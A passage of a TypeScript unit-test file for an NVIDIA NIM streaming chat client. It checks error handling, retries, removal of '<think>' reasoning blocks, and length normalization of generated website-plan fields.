    const [, init] = okFetch.mock.calls[0] as unknown as [string, RequestInit];
    expect(JSON.parse(init.body as string).response_format).toBeUndefined();

    const rateLimited = createNvidiaClient(
      "k",
      vi.fn(async () =>
        new Response(JSON.stringify({ error: { message: "rate limited" } }), {
          status: 429,
          headers: { "Content-Type": "application/json" },
        }),
      ) as never,
    );
    await expect(gen(rateLimited, "text")).rejects.toMatchObject({
      status: 429,
      message: "rate limited",
    });

    const midStream = createNvidiaClient(
      "k",
      vi.fn(async () =>
        sseResponse(
          sse([
            { choices: [{ delta: { content: "partial" } }] },
            { error: { code: 503, message: "engine overloaded" } },
          ]),
        ),
      ) as never,
    );
    await expect(gen(midStream, "text")).rejects.toMatchObject({
      status: 503,
      message: "engine overloaded",
    });
  });

  it("strips inline <think> blocks from streamed content", async () => {
    const client = createNvidiaClient(
      "k",
      vi.fn(async () =>
        sseResponse(
          sse([
            { choices: [{ delta: { content: "<think>plan the site</think>SUMMARY: ok" } }] },
          ]),
        ),
      ) as never,
    );
    const result = await gen(client, "text");
    expect(result.text).toBe("SUMMARY: ok");
  });

  it("stripThinkBlocks handles orphan closing and unclosed trailing tags", () => {
    expect(stripThinkBlocks("reasoning fragment</think>{\"ok\":true}")).toBe(
      '{"ok":true}',
    );
    expect(stripThinkBlocks("<think>cut off mid-thought")).toBe("");
    expect(stripThinkBlocks("{\"ok\":true}<think>trailing")).toBe('{"ok":true}');
  });

  it("generateJson preprocess normalizes overlong plan fields and 3-digit hex", async () => {
    const longPlan = {
      ...validPlan,
      siteName: "A".repeat(150),
      sections: [
        {
          name: "Menu".repeat(25),
          purpose: "P".repeat(350),
          content: "C".repeat(700),
        },
        {
          name: "Contact",
          purpose: "Let visitors reach out",
          content: "Hours and location details",
        },
      ],
      design: {
        ...validPlan.design,
        colors: [
          { name: "Cream".repeat(15), hex: "#fff", usage: "Background".repeat(15) },
          { name: "Espresso", hex: "#231f20", usage: "Primary text" },
        ],
      },
      features: ["F".repeat(200)],
    };
    const client = mockClient(async () => okResult(JSON.stringify(longPlan), "nvidia/test"));
    const result = await generateJson({
      systemInstruction: "s",
      prompt: "p",
      schema: planSchema,
      preprocess: normalizePlanCandidate,
      maxOutputTokens: 100,
      nvidiaClient: client,
      modelChoice: "nemotron-super",
      env: { NVIDIA_API_KEY: "nv-key" },
    });
    expect(result.data.siteName).toHaveLength(120);
    expect(result.data.sections[0].name).toHaveLength(80);
    expect(result.data.sections[0].purpose).toHaveLength(300);
    expect(result.data.sections[0].content).toHaveLength(600);
    expect(result.data.design.colors[0].name).toHaveLength(40);
    expect(result.data.design.colors[0].hex).toBe("#ffffff");
    expect(result.data.design.colors[0].usage).toHaveLength(120);
    expect(result.data.features[0]).toHaveLength(160);
    expect(normalizePlanCandidate({ siteName: "" })).toStrictEqual({
      siteName: "",
    });
  });

  it("handles non-SSE application/json responses", async () => {
    const client = createNvidiaClient(
      "k",
      vi.fn(async () =>
        new Response(
          JSON.stringify({
            model: "nvidia/nemotron-3.5-lightning-30b-a3b",
            choices: [{ message: { content: '{"ok":true}' }, finish_reason: "stop" }],
            usage: { prompt_tokens: 3, completion_tokens: 4 },
          }),
          { status: 200, headers: { "Content-Type": "application/json" } },
        ),
      ) as never,
    );
    const result = await gen(client);
    expect(result.text).toBe('{"ok":true}');
    expect(result.usage).toEqual({
      model: "nvidia/nemotron-3.5-lightning-30b-a3b",
      inputTokens: 3,
      outputTokens: 4,
    });
  });

  it("retries bare on HTTP 422", async () => {
    let calls = 0;
    const fetchFn = vi.fn(async () => {
      calls++;
      if (calls === 1) {
        return new Response(JSON.stringify({ error: { message: "unprocessable" } }), {
          status: 422,
          headers: { "Content-Type": "application/json" },
        });
      }
      return sseResponse(sse([{ choices: [{ delta: { content: "SUMMARY: ok" } }] }]));
    });
    const client = createNvidiaClient("k", fetchFn as never);
    const result = await gen(client, "text");
    expect(result.text).toBe("SUMMARY: ok");
    expect(calls).toBe(2);
    const [, secondInit] = fetchFn.mock.calls[1] as unknown as [string, RequestInit];
    const secondBody = JSON.parse(secondInit.body as string);
    expect(secondBody.stream_options).toBeUndefined();
    expect(secondBody.chat_template_kwargs).toBeUndefined();
  });

  it("empty streamed content is 503 with diagnostics, reasoning never leaked", async () => {
    const empty = createNvidiaClient(
      "k",
      vi.fn(async () =>
        sseResponse(
          sse([
            {
              model: "nvidia/nemotron-3.5-lightning-30b-a3b",
              choices: [
                {
                  delta: { content: null, reasoning_content: "thinking..." },
                  finish_reason: "length",
                },
              ],
            },
            { choices: [], usage: { prompt_tokens: 5, completion_tokens: 6 } },
          ]),
        ),
      ) as never,
    );
    let caught: unknown;
    try {
      await gen(empty, "text");
    } catch (e) {
      caught = e;
    }
    expect(caught).toMatchObject({ status: 503 });
    const msg = (caught as Error).message;
    expect(msg).toContain("NVIDIA NIM returned an empty response");
    expect(msg).toContain("finish_reason=length");
    expect(msg).toContain("contentChars=0");
    expect(msg).toContain("reasoningChars=11");
    expect(msg).not.toContain("thinking...");
  });
});
